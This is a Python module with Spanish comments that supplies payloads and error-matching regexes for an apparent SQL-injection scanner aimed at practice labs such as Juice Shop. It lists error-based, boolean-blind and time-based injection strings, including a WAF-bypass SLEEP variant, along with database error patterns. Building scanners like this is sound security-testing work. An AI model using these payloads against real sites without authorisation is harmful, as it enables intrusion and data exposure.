"""Payloads y regex de errores para sqli_probe.

Tres bloques:
- ERROR_PAYLOADS: cadenas cortas que rompen sintaxis SQL si el parámetro se
  concatena directo a una query. Se buscan errores de DB en la respuesta.
- BOOLEAN_PAIRS: pares (TRUE, FALSE) lógicamente opuestos. Si TRUE se parece
  al baseline y FALSE difiere, hay inyección boolean-based blind.
- TIME_PAYLOADS: inducen un SLEEP en la DB. Si el elapsed > threshold y el
  baseline es rápido, hay inyección time-based blind.

DB_ERROR_PATTERNS cubre las 5 DBs típicas del lab (SQLite, MySQL, Postgres,
MSSQL, Oracle) — patrones conservadores para evitar falsos positivos.
"""

from __future__ import annotations

import re

# =============================================================================
# Error-based
# =============================================================================

# Cadenas mínimas que rompen sintaxis. Mantenerlas cortas reduce el ruido en
# logs y baja la prob. de triggers WAF en labs con CSP.
ERROR_PAYLOADS: list[str] = [
	"'",
	"\"",
	"\\",
	"';",
	"')",
	"';--",
	"\") OR 1=1--",
]

# Patrones de errores de DB típicos. Se matchean case-insensitive sobre el
# body (truncado) de la respuesta. Mantenidos conservadores: un match = señal
# fuerte, poca prob. de falso positivo sobre un body HTML normal.
DB_ERROR_PATTERNS: list[str] = [
	# SQLite (Juice Shop, DVNA)
	r"SQLite3::",
	r"SQLITE_ERROR",
	r"unrecognized token",
	r"near \".+?\": syntax error",
	# MySQL / MariaDB
	r"SQL syntax.*MySQL",
	r"Warning.*mysql_",
	r"MySqlException",
	r"check the manual that corresponds to your (MySQL|MariaDB)",
	# PostgreSQL
	r"PostgreSQL.*ERROR",
	r"pg_query\(\)",
	r"unterminated quoted string",
	# Microsoft SQL Server
	r"SQLSTATE\[",
	r"Microsoft OLE DB Provider for SQL Server",
	r"Unclosed quotation mark",
	r"Incorrect syntax near",
	# Oracle
	r"ORA-\d{5}",
	r"Oracle.*Driver",
	# Generic
	r"SQL syntax.*error",
]

# Compilamos una vez; re.IGNORECASE porque los errores varían en case entre
# frameworks (p. ej. "MySQL" vs "mysql").
_COMPILED_DB_ERRORS = [re.compile(p, re.IGNORECASE) for p in DB_ERROR_PATTERNS]


def match_db_error(body: str) -> str | None:
	"""Devuelve el primer patrón que matchee, o None si no hay match.

	El valor devuelto es el patrón (string), no el match — útil como evidencia
	legible en el Finding.
	"""
	if not body:
		return None
	for regex in _COMPILED_DB_ERRORS:
		if regex.search(body):
			return regex.pattern
	return None


# =============================================================================
# Boolean-based blind
# =============================================================================

# Pares (TRUE, FALSE) con la misma forma sintáctica — si la app inyecta, TRUE
# devuelve como el baseline y FALSE rompe la consulta o devuelve vacío.
BOOLEAN_PAIRS: list[tuple[str, str]] = [
	("' OR '1'='1", "' OR '1'='2"),
	("' OR 1=1--", "' OR 1=2--"),
	("\" OR \"1\"=\"1", "\" OR \"1\"=\"2"),
	("') OR ('1'='1", "') OR ('1'='2"),
]


# =============================================================================
# Time-based blind
# =============================================================================

# Payloads que inducen un delay de N segundos. `{n}` se sustituye por el
# sleep_duration pedido por el usuario (default 5). Mantenemos variantes por
# motor de DB porque SLEEP() es MySQL, pg_sleep() es Postgres, WAITFOR es
# MSSQL. SQLite no tiene sleep nativo — no lo cubrimos aquí; para SQLite
# confiamos en error-based + boolean-based.
TIME_PAYLOADS: list[str] = [
	"' OR SLEEP({n})--",                            # MySQL / MariaDB
	"' OR (SELECT 1 FROM (SELECT(SLEEP({n})))a)--",  # MySQL (WAF bypass)
	"'; SELECT pg_sleep({n})--",                     # PostgreSQL
	"'; WAITFOR DELAY '0:0:{n}'--",                  # MSSQL
]


def render_time_payload(template: str, sleep_duration: int) -> str:
	"""Rellena `{n}` con la duración pedida. Función trivial pero explícita
	para que sea testeable aislada y para evitar confundir con f-strings.
	"""
	return template.replace("{n}", str(sleep_duration))
